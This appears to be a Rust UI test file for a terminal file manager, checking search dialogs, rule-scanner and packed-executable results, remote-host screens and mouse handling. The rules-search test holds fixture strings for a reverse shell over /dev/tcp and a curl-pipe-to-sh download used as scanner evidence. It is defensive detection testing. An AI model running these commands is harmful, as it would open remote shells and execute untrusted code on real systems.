    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Containing")?;
    ensure_text(&buffer, "Alt-C case · Alt-W whole words")?;
    let screen = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    let (x, y) = screen.find(" ab ").context("the whole words switch")?;
    assert_ne!(screen.style_at(x + 1, y), screen.style_at(x - 3, y), "whole words is on, case is off");
    check("search_contents_dialog", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));

    let source = contents_results(&mut stage)?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "finished · 187 files read · 9 binary or too large")?;
    ensure_text(&buffer, "42: // TODO: retry")?;
    check("search_contents_results", &stage, buffer)?;
    stage.state.panels[0].results.as_mut().context("results")?.expanded = true;
    stage.send(Msg::Resize { cols: 110, rows: 30 });
    let buffer = stage.render(stage.started)?;
    check("search_contents_results_expanded", &stage, buffer)?;

    stage.send(key(KeyCode::Down)).send(key(KeyCode::F(3)));
    let path = PathBuf::from("/workspace/api/src/handlers.rs");
    let (width, height) = borg_core::viewer_size(stage.state.cols, stage.state.rows);
    let pager = borg_view::Pager::new(Arc::new(source.clone().into_bytes()), width, height)?;
    let viewer = borg_core::Viewer::new(path.clone(), borg_core::Content::Text(pager));
    send_and_search(&mut stage, Msg::Opened(viewer));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1 of 2")?;
    check("search_contents_viewer", &stage, buffer)?;

    stage.send(key(KeyCode::Esc)).send(key(KeyCode::F(10))).send(key(KeyCode::F(4)));
    anyhow::ensure!(stage.state.viewer.is_none(), "the viewer closed");
    let stamp = borg_core::FileStamp { len: source.len() as u64, modified: None, inode: 1 };
    let file = borg_core::EditorFile { path, text: source, stamp };
    stage.send(Msg::EditorOpened(borg_core::EditorSlot::Screen, Ok(file)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1 of 2")?;
    ensure_text(&buffer, "let todo = queue.pop();")?;
    check("search_contents_editor", &stage, buffer)
}

#[test]
fn rules_search_dialog_and_results_name_the_rules_each_file_matched() -> Result<()> {
    use borg_core::{Action, Pointer, ResultSource, SearchKind, SearchOptions, SearchProgress, Side};
    use borg_rules::{Evidence, Level, Problem, RuleMatch};

    let mut stage = stage(GridSize { cols: 110, rows: 30 }, Motion::STILL)?;
    stage.send(Msg::Pointer(Pointer::Action(Action::Search)));
    for _ in 0..3 {
        stage.send(key(KeyCode::Tab));
    }
    stage.send(key(KeyCode::Left));
    stage.send(key(KeyCode::Left));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Rule matches")?;
    anyhow::ensure!(!Snapshot::from_buffer(buffer.clone(), &stage.palette, None).contains("Containing"));
    check("search_rules_dialog", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));

    let request = borg_core::SearchRequest {
        typos: false,
        skip: None,
        root: "/home/me/Downloads".into(),
        query: "*".into(),
        hidden: false,
        options: SearchOptions { kind: SearchKind::Rules, ..Default::default() },
    };
    stage.state.result_history[0] = Some(stage.state.panels[0].clone());
    stage.state.panels[0].open_results(ResultSource::Search { request, progress: Default::default() }, Vec::new(), 61);
    stage.state.panels[0].begin_search(61);
    let hit = |rule: &str, namespace: &str, level, offset, bytes: &[u8]| RuleMatch {
        rule: rule.into(),
        namespace: namespace.into(),
        level,
        description: None,
        false_positives: None,
        evidence: Some(Evidence { string: "$a".into(), offset, length: bytes.len() as u64, bytes: bytes.to_vec() }),
    };
    let found = |path: &str, size: u64, hits: Vec<RuleMatch>| {
        let mut file = entry(path.rsplit('/').next().unwrap_or(path), EntryKind::File, size, RECENT, false);
        file.source = Some(path.into());
        (file, hits)
    };
    let user = "/home/me/.config/borg-commander/rules/stealers.yar";
    let found = vec![
        found(
            "/home/me/Downloads/setup.sh",
            4_812,
            vec![
                hit("reverse_shell", borg_rules::BUILT_IN, Level::Alert, 912, b"bash -i >& /dev/tcp/203.0.113.7/4444"),
                hit(
                    "download_and_run",
                    borg_rules::BUILT_IN,
                    Level::Notice,
                    120,
                    b"curl -fsSL https://example.net/i | sh",
                ),
            ],
        ),
        found(
            "/home/me/Downloads/tool",
            2_310_144,
            vec![hit("upx_packed", borg_rules::BUILT_IN, Level::Notice, 236, b"UPX!")],
        ),
        found(
            "/home/me/Downloads/Invoice.app.zip",
            88_412,
            vec![hit("MacStealer_Prompt", user, Level::Warning, 4_096, b"\x00\x01display dialog")],
        ),
    ];
    stage.send(Msg::RuleHits { side: Side::Left, generation: 61, found });
    let left_out =
        vec![Problem { file: "/home/me/.config/borg-commander/rules/old.yar".into(), message: "syntax error".into() }];
    let progress = SearchProgress { visited: 240, read: 230, unread: 2, rules: 16, left_out, ..Default::default() };
    stage.send(Msg::SearchProgress { side: Side::Left, generation: 61, progress });
    stage.send(Msg::Listed { side: Side::Left, generation: 61, error: None });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "230 files scanned with 16 rules")?;
    ensure_text(&buffer, "reverse_shell +1")?;
    check("search_rules_results", &stage, buffer)?;
    stage.state.panels[0].results.as_mut().context("results")?.expanded = true;
    stage.send(Msg::Resize { cols: 110, rows: 30 });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "rule files left out: 1")?;
    ensure_text(&buffer, "MacStealer_Prompt 00 01 64 69")?;
    check("search_rules_results_expanded", &stage, buffer)
}

#[test]
fn packed_executables_show_how_much_of_their_code_has_high_entropy() -> Result<()> {
    use borg_core::{Action, Pointer, ResultSource, SearchKind, SearchOptions, SearchProgress, Side};
    use borg_view::entropy::{BLOCK, Entropy, Tally};

    let mut stage = stage(GridSize { cols: 110, rows: 30 }, Motion::STILL)?;
    stage.send(Msg::Pointer(Pointer::Action(Action::Search)));
    for _ in 0..3 {
        stage.send(key(KeyCode::Tab));
    }
    stage.send(key(KeyCode::Left));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Packed executables")?;
    anyhow::ensure!(!Snapshot::from_buffer(buffer.clone(), &stage.palette, None).contains("Containing"));
    check("search_packed_dialog", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));

    let request = borg_core::SearchRequest {
        typos: false,
        skip: None,
        root: "/home/me/Downloads".into(),
        query: "*".into(),
        hidden: false,
        options: SearchOptions { kind: SearchKind::Packed, ..Default::default() },
    };
    stage.state.result_history[0] = Some(stage.state.panels[0].clone());
    stage.state.panels[0].open_results(ResultSource::Search { request, progress: Default::default() }, Vec::new(), 62);
    stage.state.panels[0].begin_search(62);
    let high = Entropy::of(&(0..=255u8).cycle().take(BLOCK as usize).collect::<Vec<_>>());
    let code = Entropy::of(&[0x48, 0x89, 0xe5, 0xc3, 0x55, 0x8b].repeat(700));
    let found = |path: &str, size: u64, blocks: u64, high_blocks: u64| {
        let mut file = entry(path.rsplit('/').next().unwrap_or(path), EntryKind::File, size, RECENT, false);
        file.source = Some(path.into());
        let mut tally = Tally::default();
        (0..blocks).for_each(|block| tally.add(block * BLOCK, if block < blocks - high_blocks { code } else { high }));
        (file, tally)
    };
    let found = vec![
        found("/home/me/Downloads/tool", 2_310_144, 560, 548),
        found("/home/me/Downloads/updater/helper", 812_032, 196, 141),
    ];
    stage.send(Msg::PackedHits { side: Side::Left, generation: 62, found });
    let progress = SearchProgress { visited: 240, read: 37, unread: 201, ..Default::default() };
    stage.send(Msg::SearchProgress { side: Side::Left, generation: 62, progress });
    stage.send(Msg::Listed { side: Side::Left, generation: 62, error: None });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "37 programs read · 201 other files")?;
    ensure_text(&buffer, "97% high · max 8")?;
    check("search_packed_results", &stage, buffer)
}

#[test]
fn contents_results_preview_and_edit_their_match_beside_the_list() -> Result<()> {
    use borg_core::{Aside, EditorSlot, Effect, Peek, Peeked, Side};
    use std::sync::Arc;

    let mut stage = stage(GridSize { cols: 110, rows: 30 }, Motion::STILL)?;
    let source = contents_results(&mut stage)?;
    stage.send(key(KeyCode::Down));
    let effects = borg_core::update(&mut stage.state, ctrl('q'), stage.started);
    let Some(Effect::Peek { path, at: Some(at), size, .. }) =
        effects.into_iter().find(|effect| matches!(effect, Effect::Peek { .. }))
    else {
        anyhow::bail!("the quick view asks for the match")
    };
    let mut pager = borg_view::Pager::for_path(Arc::new(source.clone().into_bytes()), &path, size.0, size.1)?;
    borg_core::land_on_match(&mut pager, &at, &|_| true)?;
    stage.send(Msg::Peeked(Peeked {
        aside: Aside::QuickView,
        path: path.clone(),
        at: Some(at),
        peek: Peek::Text(pager),
    }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "// TODO: retry on timeout")?;
    check("search_contents_quick_view", &stage, buffer)?;

    let slot = EditorSlot::Panel(Side::Right);
    let alt_e = Msg::Key(KeyEvent::new(KeyCode::Char('e'), KeyModifiers::ALT));
    let effects = borg_core::update(&mut stage.state, alt_e, stage.started);
    anyhow::ensure!(effects == [Effect::OpenEditor { path: path.clone(), slot }], "the other panel takes the editor");
    let stamp = borg_core::FileStamp { len: source.len() as u64, modified: None, inode: 1 };
    stage.send(Msg::EditorOpened(slot, Ok(borg_core::EditorFile { path, text: source, stamp })));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1 of 2")?;
    ensure_text(&buffer, "app.js")?;
    check("search_contents_editor_beside", &stage, buffer)
}

#[test]
fn results_panel_resizes_without_buffer_overrun() -> Result<()> {
    let mut stage = collected_stage(SIZE)?;
    for (cols, rows) in [(1, 1), (4, 3), (20, 8), (80, 24), (193, 40)] {
        stage.send(Msg::Resize { cols, rows });
        stage.render(stage.started)?;
    }
    Ok(())
}

#[test]
fn mouse_sort_headers_and_group_rows_match_results_geometry() -> Result<()> {
    use borg_core::{Pointer, Side, SortKey};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = collected_stage(GridSize { cols: 132, rows: 28 })?;
    let click = |x, y| MouseEvent {
        kind: MouseEventKind::Down(MouseButton::Left),
        column: x,
        row: y,
        modifiers: KeyModifiers::NONE,
    };
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (x, y) = screen.find("Size").unwrap();
    let hit = borg_ui::mouse_input(&stage.state, click(x, y), false, stage.started).unwrap();
    assert!(matches!(hit, Msg::Pointer(Pointer::ResultSort { side: Side::Left, key: SortKey::Size })));
    stage.send(hit);
    assert_eq!(stage.state.active_panel().sort().key, SortKey::Size);
    assert!(stage.state.active_panel().sort().reverse);
    stage.state.panels[0].group_results(borg_core::ResultGroup::Folder);
    let before = stage.state.active_panel().len();
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (x, y) = screen.find("/workspace/api · 1").unwrap();
    let hit = borg_ui::mouse_input(&stage.state, click(x, y), true, stage.started).unwrap();
    stage.send(hit);
    assert_eq!(stage.state.active_panel().len(), before - 1);
    stage.send(ctrl('q'));
    let preview = stage.state.layout(stage.started).panels[1];
    let scroll = MouseEvent {
        kind: MouseEventKind::ScrollDown,
        column: preview.x + 1,
        row: preview.y + 1,
        modifiers: KeyModifiers::NONE,
    };
    assert!(matches!(
        borg_ui::mouse_input(&stage.state, scroll, false, stage.started),
        Some(Msg::Pointer(Pointer::ScrollDocument(_)))
    ));
    Ok(())
}

#[test]
fn discovery_windows_and_folder_totals() -> Result<()> {
    use borg_core::{
        Action, Collection, Pointer, ResultSource, SearchKind, SearchOptions, SearchProgress, SearchRequest,
    };
    let mut stage = collected_stage(GridSize { cols: 132, rows: 28 })?;
    stage.state.collections = (0..24)
        .map(|index| Collection {
            name: format!("Workspace bundle {index:02}"),
            entries: stage.state.panels[0].entries().to_vec(),
        })
        .collect();
    stage.send(Msg::Pointer(Pointer::Action(Action::OpenCollection)));
    stage.send(key(KeyCode::End));
    let buffer = stage.render(stage.started)?;
    check("collections_chooser", &stage, buffer)?;
    stage.send(key(KeyCode::F(7)));
    stage.send(Msg::Paste("Release notes".into()));
    let buffer = stage.render(stage.started)?;
    check("collection_create", &stage, buffer)?;
    stage.send(key(KeyCode::Esc)).send(key(KeyCode::Esc));
    stage.send(Msg::Pointer(Pointer::Action(Action::AnalyzeSpace)));
    let buffer = stage.render(stage.started)?;
    check("space_search_dialog", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));
    let mut cache = entry("node_modules", EntryKind::Dir, 812_045_312, RECENT, false);
    cache.source = Some("/workspace/website/node_modules".into());
    cache.usage = Some(borg_vfs::FolderUsage { files: 72_419, folders: 3_128, partial: false, ..Default::default() });
    let mut build = entry("target", EntryKind::Dir, 4_521_148_416, RECENT, false);
    build.source = Some("/workspace/service/target".into());
    build.usage = Some(borg_vfs::FolderUsage { files: 12_804, folders: 294, partial: false, ..Default::default() });
    let mut partial = entry("cache", EntryKind::Dir, 123_456_789, RECENT, false);
    partial.source = Some("/workspace/archive/cache".into());
    partial.usage = Some(borg_vfs::FolderUsage { files: 9_240, folders: 129, partial: true, ..Default::default() });
    stage.state.panels[0].open_results(
        ResultSource::Search {
            request: SearchRequest {
                typos: false,
                skip: None,
                root: "/workspace".into(),
                query: "*".into(),
                hidden: true,
                options: SearchOptions { kind: SearchKind::FolderTotals, ..Default::default() },
            },
            progress: Box::new(SearchProgress {
                measured: at(RECENT),
                visited: 99_104,
                errors: 1,
                ..Default::default()
            }),
        },
        vec![cache, build, partial],
        80,
    );
    stage.state.panels[0].set_sort(borg_core::Sort { key: borg_core::SortKey::Size, reverse: true });
    stage.state.panels[0].results.as_mut().unwrap().expanded = true;
    let buffer = stage.render(stage.started)?;
    check("folder_sizes", &stage, buffer)?;
    stage.state.panels[0].cache_observations();
    let buffer = stage.render(stage.started)?;
    check("folder_sizes_cached", &stage, buffer)?;
    stage.send(key(KeyCode::F(8)));
    let buffer = stage.render(stage.started)?;
    check("folder_delete_confirm", &stage, buffer)?;
    stage.send(key(KeyCode::Esc)).send(key(KeyCode::F(10)));
    let buffer = stage.render(stage.started)?;
    check("quit_confirm", &stage, buffer)
}

#[test]
fn remote_session_removal_confirmation_and_progress() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, project(), CLOCK)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('h'), KeyModifiers::ALT)));
    stage.send(Msg::RemoteCatalog {
        choices: vec![borg_core::RemoteChoice {
            machine: "production".into(),
            session: Some("junk".into()),
            name: "Scratch".into(),
            ..Default::default()
        }],
        complete: true,
    });
    stage.send(key(KeyCode::Delete));
    let buffer = stage.render(stage.started)?;
    check("remote_session_remove_confirm", &stage, buffer)?;
    stage.send(key(KeyCode::Char('y')));
    let buffer = stage.render(stage.started)?;
    check("remote_session_removing", &stage, buffer)
}

#[test]
fn remote_host_update_confirmation_and_progress() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, project(), CLOCK)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('h'), KeyModifiers::ALT)));
    stage.send(Msg::RemoteCatalog {
        choices: vec![borg_core::RemoteChoice {
            machine: "production".into(),
            session: Some("default".into()),
            name: "Default".into(),
            info: borg_core::RemoteHostInfo {
                version: Some("0.10.0".into()),
                platform: Some("linux / x86_64".into()),
                service: Some(true),
                latency_ms: Some(38),
                relay: "wss://relay.example".into(),
                exchange: None,
            },
            ..Default::default()
        }],
        complete: true,
    });
    let buffer = stage.render(stage.started)?;
    check("remote_host_shortcuts", &stage, buffer)?;
    stage.send(key(KeyCode::Char('u')));
    let buffer = stage.render(stage.started)?;
    check("remote_host_update_confirm", &stage, buffer)?;
    stage.send(key(KeyCode::Char('y')));
    let buffer = stage.render(stage.started)?;
    check("remote_host_updating", &stage, buffer)
}

#[test]
fn remote_colony_lists_incoming_clients_and_their_connection_status() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, project(), CLOCK)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('h'), KeyModifiers::ALT)));
    stage.send(Msg::RemoteCatalog { choices: Vec::new(), complete: true });
    stage.send(Msg::RemoteClients(vec![
        borg_core::RemoteClient {
            name: "dev@laptop".into(),
            fingerprint: "aabb-ccdd-eeff-0011".into(),
            connections: Some(3),
            key_changed: Some(borg_core::KeyChange { when: "2026-11-09".into(), was: "0102-0304-0506-0708".into() }),
        },
        borg_core::RemoteClient {
            name: "workstation".into(),
            fingerprint: "1122:3344:5566".into(),
            connections: Some(0),
            key_changed: None,
        },
        borg_core::RemoteClient {
            name: "old-host-status".into(),
            fingerprint: "7788:99aa:bbcc".into(),
            connections: None,
            key_changed: None,
        },
    ]));
    let buffer = stage.render(stage.started)?;
    check("remote_colony_clients", &stage, buffer)?;
    stage.send(key(KeyCode::Tab));
    let buffer = stage.render(stage.started)?;
    check("remote_colony_no_outgoing_hosts", &stage, buffer)
}

#[test]
fn remote_mirror_connection_progress_and_failure() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, project(), CLOCK)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('h'), KeyModifiers::ALT)));
    stage.send(Msg::RemoteCatalog {
        choices: vec![borg_core::RemoteChoice {
            machine: "production".into(),
            session: Some("default".into()),
            name: "Default".into(),
            ..Default::default()
        }],
        complete: true,
    });
    stage.send(key(KeyCode::Char('m')));
    let buffer = stage.render(stage.started)?;
    check("remote_mirror_connecting", &stage, buffer)?;
    stage.send(Msg::RemoteMirrorConnected(Err(
        "Connection timed out after 10 seconds while loading the remote screen.".into(),
    )));
    let buffer = stage.render(stage.started)?;
    check("remote_mirror_connection_failed", &stage, buffer)
}

#[test]
fn shell_exit_confirmation_defaults_to_keep_running() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, project(), CLOCK)?;
    stage.send(Msg::Signal(borg_term::ShellSignal::ExitRequested { token: "123".into() }));
    let buffer = stage.render(stage.started)?;
    check("shell_exit_confirmation", &stage, buffer)
}

#[test]
fn discovery_mouse_targets_and_tiny_windows() -> Result<()> {
    use borg_core::{Action, Overlay, Pointer};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = collected_stage(GridSize { cols: 132, rows: 28 })?;
    let click = |column, row| MouseEvent {
        kind: MouseEventKind::Down(MouseButton::Left),
        column,
        row,
        modifiers: KeyModifiers::NONE,
    };
    let bar = stage.state.layout(stage.started).keybar;
    assert!(matches!(
        borg_ui::mouse_input(&stage.state, click(bar.x, bar.y + 1), false, stage.started),
        Some(Msg::Pointer(Pointer::Action(Action::BrowseRemotes)))
    ));
    stage.send(Msg::Pointer(Pointer::Action(Action::Quit)));
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (x, y) = screen.find("[ No ]").unwrap();
    assert!(matches!(
        borg_ui::mouse_input(&stage.state, click(x, y), false, stage.started),
        Some(Msg::Pointer(Pointer::Confirm(false)))
    ));
    stage.send(key(KeyCode::Esc));
    stage.state.collections.push(borg_core::Collection { name: "Bundle".into(), entries: Vec::new() });
    stage.send(Msg::Pointer(Pointer::Action(Action::OpenCollection)));
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (x, y) = screen.find("F7: New collection").unwrap();
    assert!(matches!(
        borg_ui::mouse_input(&stage.state, click(x, y), false, stage.started),
        Some(Msg::Pointer(Pointer::NewCollection))
    ));
    stage.send(key(KeyCode::Esc));
    for (cols, rows) in [(1, 1), (4, 3), (20, 8), (44, 12), (193, 40)] {
        stage.send(Msg::Resize { cols, rows });
        stage.emulator.resize(GridSize::console(cols, rows));
        stage.send(Msg::Pointer(Pointer::Action(Action::AnalyzeSpace)));
        stage.render(stage.started)?;
        assert!(matches!(stage.state.overlay, Some(Overlay::Search(_))));
        stage.send(key(KeyCode::Esc));
        stage.send(Msg::Pointer(Pointer::Action(Action::OpenCollection)));
        stage.render(stage.started)?;
        stage.send(key(KeyCode::Esc));
        stage.state.overlay = None;
    }
    Ok(())
}

#[test]
fn search_controls_have_distinct_boundaries_and_labels_in_each_theme() -> Result<()> {
    use borg_core::{Action, Pointer};
    for theme in ["neon", "classic", "midnight"] {
        let mut stage = stage(GridSize { cols: 110, rows: 26 }, Motion::STILL)?;
        select_theme(&mut stage, theme);
        stage.send(Msg::Pointer(Pointer::Action(Action::Search)));
        for _ in 0..borg_core::HIDDEN_FIELD {
            stage.send(key(KeyCode::Tab));
        }
        let buffer = stage.render(stage.started)?;
        let screen = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
        let (x, y) = screen.find("Name or glob").unwrap();
        let row = &screen.lines()[usize::from(y)];
        let field =
            row.chars().enumerate().skip(usize::from(x) + "Name or glob".len()).find(|(_, c)| *c == '[').unwrap().0
                as u16;
        assert_ne!(screen.style_at(x, y).bg, screen.style_at(field + 2, y).bg, "{theme}: field blends into label");
        assert!(row.chars().skip(usize::from(field)).any(|c| c == ']'));
        assert!(!screen.contains("guaranteed freed space"));
        assert!(!screen.contains("Folder totals find"));
        assert!(!screen.contains("folder totals only"));
        check(&format!("search_fields_{theme}"), &stage, buffer)?;
        let (x, y) = screen.find("[ Enter: Search ]").unwrap();
        let event = crossterm::event::MouseEvent {
            kind: crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left),
            column: x,
            row: y,
            modifiers: KeyModifiers::NONE,
        };
        let hit = borg_ui::mouse_input(&stage.state, event, false, stage.started).unwrap();
        assert!(matches!(hit, Msg::Pointer(Pointer::SearchStart)));
        stage.send(hit);
        assert!(stage.state.overlay.is_none());
        assert!(stage.state.active_panel().is_results());
    }
    Ok(())
}

#[test]
fn recent_searches_are_listed_under_the_form_marked_while_recalled_and_taken_with_a_click() -> Result<()> {
    use borg_core::{Action, Overlay, PastSearch, Pointer, SearchHistory};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = stage(GridSize { cols: 110, rows: 30 }, Motion::STILL)?;
    let past = |query: &str, root: &str| PastSearch { query: query.into(), root: root.into() };
    stage.state.search_history = SearchHistory::new(vec![
        past("*регламент*", "/home/me/projects/borg"),
        past("ext:rs -test", "/home/me/projects/borg"),
        past("invoice size:>1m", "/home/me/Documents"),
        past("type:image mod:<7d", "/"),
    ]);
    stage.send(Msg::Pointer(Pointer::Action(Action::Search)));
    stage.send(ctrl('p'));
    stage.send(ctrl('p'));
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    assert!(screen.contains("Recent searches"));
    assert!(screen.contains("invoice size:>1m  in ~/Documents"));
    assert!(screen.contains("type:image mod:<7d  in /"));
    let (x, y) = screen.find("invoice size").unwrap();
    assert_ne!(screen.style_at(x, y - 1).bg, screen.style_at(x, y).bg, "the recalled search is marked");
    check("search_recent", &stage, buffer)?;
    let (x, y) = screen.find("invoice size").unwrap();
    let click =
        MouseEvent { kind: MouseEventKind::Down(MouseButton::Left), column: x, row: y, modifiers: KeyModifiers::NONE };
    let hit = borg_ui::mouse_input(&stage.state, click, false, stage.started).unwrap();
    assert!(matches!(hit, Msg::Pointer(Pointer::SearchRecent(2))));
    stage.send(hit);
    let Some(Overlay::Search(form)) = &stage.state.overlay else { panic!("the search window stays open") };
    assert_eq!(form.pattern.text(), "invoice size:>1m");
    Ok(())
}

#[test]
fn what_searches_leave_out_opens_from_the_search_dialog_and_is_edited_with_keys_and_clicks() -> Result<()> {
    use borg_core::{Action, Overlay, Pointer};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = stage(GridSize { cols: 110, rows: 30 }, Motion::STILL)?;
    stage.state.settings.search.exclude = vec!["*.min.js".into()];
    stage.send(Msg::Pointer(Pointer::Action(Action::Search)));
    let click = |screen: &Snapshot, text: &str| {
        let (column, row) =
            screen.find(text).unwrap_or_else(|| panic!("{text} on screen\n{}", screen.lines().join("\n")));
        MouseEvent { kind: MouseEventKind::Down(MouseButton::Left), column, row, modifiers: KeyModifiers::NONE }
    };
    let screen = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
    let hit = borg_ui::mouse_input(&stage.state, click(&screen, "F4 Edit"), false, stage.started).unwrap();
    assert!(matches!(hit, Msg::Pointer(Pointer::EditExclusions)));
    stage.send(hit);
    let screen = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
    for text in ["Leave out of searches", "[x] Generated folders", "[x] What .gitignore", "*.min.js", "+ Add a pattern"]
    {
        assert!(screen.contains(text), "{text} missing\n{}", screen.lines().join("\n"));
    }
    let hit = borg_ui::mouse_input(&stage.state, click(&screen, "+ Add a pattern"), false, stage.started).unwrap();
    assert!(matches!(hit, Msg::Pointer(Pointer::Exclusion(3))));
    stage.send(hit);
    for c in "Library/Caches/".chars() {
        stage.send(key(KeyCode::Char(c)));
    }
    stage.send(key(KeyCode::Enter));
    assert_eq!(stage.state.settings.search.exclude, ["*.min.js", "Library/Caches/"]);
    let screen = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
    let hit = borg_ui::mouse_input(&stage.state, click(&screen, "[x] What"), false, stage.started).unwrap();
    stage.send(hit);
    assert!(!stage.state.settings.search.ignore_files);
    stage.send(key(KeyCode::Esc));
    assert!(matches!(stage.state.overlay, Some(Overlay::Search(_))));
    Ok(())
}

#[test]
fn two_row_footer_keeps_actions_visible_and_mouse_targets_on_their_rows() -> Result<()> {
    use borg_core::{Action, Pointer};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = stage(GridSize { cols: 132, rows: 28 }, Motion::STILL)?;
    let footer = stage.state.layout(stage.started).keybar;
    let click = |column, row| MouseEvent {
        kind: MouseEventKind::Down(MouseButton::Left),
        column,
        row,
        modifiers: KeyModifiers::NONE,
    };
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    assert_eq!(footer.height, 2);
    assert_eq!(footer.bottom(), stage.state.rows);
    assert!(screen.lines()[usize::from(footer.y)].contains("F1Help"));
    assert!(screen.lines()[usize::from(footer.y + 1)].starts_with("Alt-H Remote hosts"));
    assert!(!screen.lines()[0].contains("Ctrl-F Search"));
    let (x, y) = screen.find("Ctrl-F Search").unwrap();
    assert!(matches!(
        borg_ui::mouse_input(&stage.state, click(x, y), false, stage.started),
        Some(Msg::Pointer(Pointer::Action(Action::Search)))
    ));
    check("two_row_shortcuts", &stage, buffer)?;
    stage.state.notice = Some("Copied 1 file".into());
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    let notice = &screen.lines()[usize::from(footer.y + 1)];
    assert_eq!(notice.split("◈ Borg Commander").next().unwrap().trim(), "Copied 1 file");
    let (x, y) = screen.find("F10Quit").unwrap();
    assert!(matches!(
        borg_ui::mouse_input(&stage.state, click(x, y), false, stage.started),
        Some(Msg::Pointer(Pointer::Action(Action::Quit)))
    ));
    assert!(matches!(
        borg_ui::mouse_input(&stage.state, click(footer.x, footer.y + 1), false, stage.started),
        Some(Msg::Pointer(Pointer::DismissNotice))
    ));
    check("two_row_shortcuts_notice", &stage, buffer)
}

#[test]
fn result_title_controls_maximize_restore_and_fold_the_clicked_pane() -> Result<()> {
    use borg_core::{Action, Pointer, Side};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = collected_stage(GridSize { cols: 132, rows: 28 })?;
    let click = |column, row| MouseEvent {
        kind: MouseEventKind::Down(MouseButton::Left),
        column,
        row,
        modifiers: KeyModifiers::NONE,
    };
    let path = stage.state.active_panel().hovered_entry().unwrap().identity().to_path_buf();
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    assert!(stage.state.layout(stage.started).panels.iter().all(|rect| !rect.is_empty()));
    let (x, y) = screen.find("[+]").unwrap();
    let hit = borg_ui::mouse_input(&stage.state, click(x, y), false, stage.started).unwrap();
    assert!(matches!(
        hit,
        Msg::Pointer(Pointer::ResultControl { side: Side::Left, action: Action::SetExpanded(true) })
    ));
    check("results_default_pane", &stage, buffer)?;
    stage.send(hit);
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    assert!(stage.state.layout(stage.started).panels[1].is_empty());
    let (x, y) = screen.find("[=]").unwrap();
    let restore = borg_ui::mouse_input(&stage.state, click(x, y), false, stage.started).unwrap();
    check("results_maximized_controls", &stage, buffer)?;
    stage.send(restore);
    assert!(!stage.state.layout(stage.started).panels[1].is_empty());
    stage.state.active = Side::Right;
    let buffer = stage.render(stage.started)?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (x, y) = screen.find("[-]").unwrap();
    let hit = borg_ui::mouse_input(&stage.state, click(x, y), false, stage.started).unwrap();
    stage.send(hit);
    assert_eq!(stage.state.active, Side::Left);
    assert!(!stage.state.active_panel().is_results());
    stage.send(Msg::Pointer(Pointer::Action(Action::BackResults)));
    assert!(stage.state.active_panel().is_results());
    assert_eq!(stage.state.active_panel().hovered_entry().unwrap().identity(), path);
    assert_eq!(stage.state.active_panel().marked_count(), 1);
    Ok(())
}

fn size_tree_stage() -> Result<Stage> {
    use borg_core::{ResultSource, SearchKind, SearchOptions, SearchProgress, SearchRequest, Sort, SortKey};
    let mut stage = stage(GridSize { cols: 132, rows: 28 }, Motion::STILL)?;
    stage.state.settings.preferences.nerd_font = true;
    let theme = stage.state.appearance.choices().iter().position(|c| c.id == "neon").unwrap();
    stage.state.appearance.select(theme, stage.started, Duration::ZERO);
    let entries = [
        ("/workspace/project", 6_301_000_000, 84_310, true),
        ("/workspace/project/target", 4_600_000_000, 51_200, false),
        ("/workspace/project/target/debug", 4_200_000_000, 48_000, false),
        ("/workspace/project/target/debug/deps", 3_100_000_000, 30_000, false),
        ("/workspace/project/target/release", 400_000_000, 3_200, false),
        ("/workspace/project/assets", 1_700_000_000, 33_000, true),
